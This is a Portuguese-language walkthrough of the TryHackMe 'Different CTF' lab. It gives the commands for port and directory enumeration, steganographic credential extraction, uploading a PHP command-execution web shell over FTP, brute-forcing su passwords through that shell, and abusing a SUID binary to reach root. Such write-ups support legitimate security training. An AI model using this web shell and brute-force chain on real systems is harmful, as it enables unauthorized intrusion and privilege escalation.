# Different CTF

Sala: [Different CTF](https://tryhackme.com/room/adana) · Categoria: Challenge · Dificuldade: Hard

## Preparação

Inicie apenas a Lab Machine e conecte a Kali local à VPN. Substitua `<IP>` pelo endereço exibido na sala. Execute os comandos no diretório deste guia no clone do repositório, para encontrar os auxiliares em `scripts/`. A aplicação WordPress anuncia o nome `adana.thm`; use o endereço IP em `curl` com o cabeçalho `Host` para não depender de uma alteração em `/etc/hosts`.

```bash
IP='<IP>'
nmap -Pn -sV -p- --min-rate 1000 "$IP"
curl -sSI "http://$IP/" | grep -Ei 'server:|link:'
```

## Tarefa 1, pergunta 1 - How many ports are open ?

Conte as portas TCP marcadas como `open` no scan completo. Na instância examinada, os serviços eram FTP (`vsftpd`) e HTTP (`Apache`).

Resposta: `...`

## Tarefa 1, pergunta 2 - What is the name of the secret directory ?

Faça enumeração de diretórios no servidor HTTP. O diretório de anúncios contém uma imagem JPEG e a lista de palavras usada na próxima etapa. A pergunta aceita o **caminho com barra inicial e final**.

```bash
gobuster dir -u "http://$IP/" \
  -w /usr/share/wordlists/dirb/common.txt -x php,html
curl -fsS "http://$IP/announcements/"
```

Resposta: `/an...`

## Tarefa 2, pergunta 1 - Web flag ?

Baixe os dois arquivos do diretório. `stegseek` testa a lista contra a imagem; o texto extraído é Base64 e revela as credenciais FTP da **sua instância**.

```bash
curl -fsS -o ant.jpg "http://$IP/announcements/austrailian-bulldog-ant.jpg"
curl -fsS -o wordlist.txt "http://$IP/announcements/wordlist.txt"
stegseek ant.jpg wordlist.txt ftp-codificado.txt
base64 -d ftp-codificado.txt
```

Anote o usuário e a senha obtidos, configure `FTP_USER` e `FTP_PASS`, e confirme que a conta enxerga a raiz do WordPress. A aplicação que corresponde ao FTP responde no virtual host `subdomain.adana.thm`, identificável por enumeração de subdomínios e pelo cabeçalho `Link` retornado pelo servidor.

```bash
FTP_USER='<USUARIO_EXTRAIDO>'
FTP_PASS='<SENHA_EXTRAIDA>'
curl -fsS --user "$FTP_USER:$FTP_PASS" "ftp://$IP/"
ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-110000.txt \
  -u "http://$IP/" -H 'Host: FUZZ.adana.thm' -ac
curl -sSI -H 'Host: subdomain.adana.thm' "http://$IP/" | grep -i link
```

Envie um arquivo PHP mínimo pelo FTP e dê permissão de leitura ao servidor web; arquivos recém enviados podem ficar com modo `600` e causar HTTP 500.

```bash
printf '%s\n' '<?php if (isset($_GET["cmd"])) system($_GET["cmd"]); ?>' > shell.php
curl -fsS --user "$FTP_USER:$FTP_PASS" -T shell.php "ftp://$IP/shell.php"
curl -fsS --user "$FTP_USER:$FTP_PASS" \
  -Q 'SITE CHMOD 644 shell.php' "ftp://$IP/" > /dev/null
curl -fsSG -H 'Host: subdomain.adana.thm' \
  --data-urlencode 'cmd=id' "http://$IP/shell.php"
```

Com a execução como `www-data`, liste `/var/www/html`, identifique o arquivo de flag web e leia-o pelo mesmo parâmetro `cmd`.

```bash
curl -fsSG -H 'Host: subdomain.adana.thm' \
  --data-urlencode 'cmd=ls -la /var/www/html' "http://$IP/shell.php"
curl -fsSG -H 'Host: subdomain.adana.thm' \
  --data-urlencode 'cmd=cat /var/www/html/<ARQUIVO_DA_FLAG_WEB>' "http://$IP/shell.php"
```

Resposta: `THM{343...}`

## Tarefa 2, pergunta 2 - User flag ?

O diretório pessoal de `hakanbey` não é acessível por `www-data`. As senhas descobertas na esteganografia e no FTP compartilham o prefixo `123adana`. O [auxiliar PTY](scripts/different_su.py) testa `su` sem terminal interativo; envie-o pelo FTP e ajuste a permissão para `644`. O [testador da lista](scripts/different_brute.py) acrescenta o prefixo a cada palavra e consulta o shell PHP com concorrência limitada. Execute-o na Kali e guarde a senha encontrada na sua instância.

```bash
curl -fsS --user "$FTP_USER:$FTP_PASS" -T scripts/different_su.py "ftp://$IP/different_su.py"
curl -fsS --user "$FTP_USER:$FTP_PASS" \
  -Q 'SITE CHMOD 644 different_su.py' "ftp://$IP/" > /dev/null
USER_PASS="$(python3 scripts/different_brute.py "$IP" wordlist.txt --workers 24)"
remote() {
  curl -fsSG -H 'Host: subdomain.adana.thm' \
    --data-urlencode "cmd=$*" "http://$IP/shell.php"
}
remote "python3 different_su.py hakanbey $USER_PASS cat /home/hakanbey/user.txt"
```

Resposta: `THM{8ba...}`

## Tarefa 2, pergunta 3 - Root flag ?

Use a função `remote` da etapa anterior para executar os comandos no alvo como `hakanbey`. `ltrace` mostra as chamadas sucessivas a `strcat` no binário SUID `/usr/bin/binary`; concatene os fragmentos na ordem exibida e informe a cadeia resultante ao binário. O programa copia `/root/root.jpg` para a casa de `hakanbey` e fornece a pista do offset hexadecimal `0x20`.

```bash
remote "python3 different_su.py hakanbey $USER_PASS ltrace /usr/bin/binary"
remote "python3 different_su.py hakanbey $USER_PASS --input <CADEIA_CONCATENADA> /usr/bin/binary"
remote "python3 different_su.py hakanbey $USER_PASS cp /home/hakanbey/root.jpg /var/www/subdomain/root.jpg"
```

Baixe a imagem pelo virtual host. Os 16 bytes a partir do offset `0x20`, codificados em **Ascii85**, revelam `root:<SENHA>`. `base64.a85encode` usa o alfabeto correspondente ao passo “To Base85” do CyberChef; `b85encode` emprega outro alfabeto e produz resultado incorreto.

```bash
curl -fsS -H 'Host: subdomain.adana.thm' \
  -o root.jpg "http://$IP/root.jpg"
dd if=root.jpg bs=1 skip=32 count=16 status=none | \
  python3 -c 'import base64,sys; print(base64.a85encode(sys.stdin.buffer.read()).decode())'
ROOT_PASS='<SENHA_DECODIFICADA>'
remote "python3 different_su.py root $ROOT_PASS cat /root/root.txt"
```

Ao terminar, apague do virtual host os arquivos que você enviou ou copiou, e encerre a Lab Machine.

Resposta: `THM{c5a...}`

## Arquivos auxiliares

| Arquivo | Uso |
| --- | --- |
| [different_brute.py](scripts/different_brute.py) | Gera candidatos com o prefixo observado e testa `su` pela instância web, com concorrência limitada. |
| [different_su.py](scripts/different_su.py) | Abre um PTY, autentica `su` e passa a cadeia pedida pelo binário SUID quando necessário. |
